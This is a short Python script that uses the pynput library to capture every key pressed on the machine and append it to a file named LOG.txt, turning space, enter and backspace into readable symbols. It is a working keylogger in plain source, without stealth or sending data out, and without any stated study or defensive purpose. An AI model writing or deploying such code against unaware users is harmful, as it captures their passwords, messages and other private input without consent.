from pynput.keyboard import Key, Listener

def writetofile(key):
    try:
        # Normal character keys
        letter = key.char
    except AttributeError:
        # Special keys
        if key == Key.space:
            letter = ' '
        elif key == Key.enter:
            letter = '\n'
        elif key == Key.backspace:
            letter = '<-'
        elif key in [Key.shift, Key.shift_r, Key.shift_l,
                     Key.ctrl, Key.ctrl_l, Key.ctrl_r,
                     Key.alt, Key.alt_l, Key.alt_r]:
            letter = ''
        else:
            letter = f'[{key}]'

    print(letter)

    with open("LOG.txt", "a") as f:
        f.write(letter)

with Listener(on_press=writetofile) as l:
    l.join()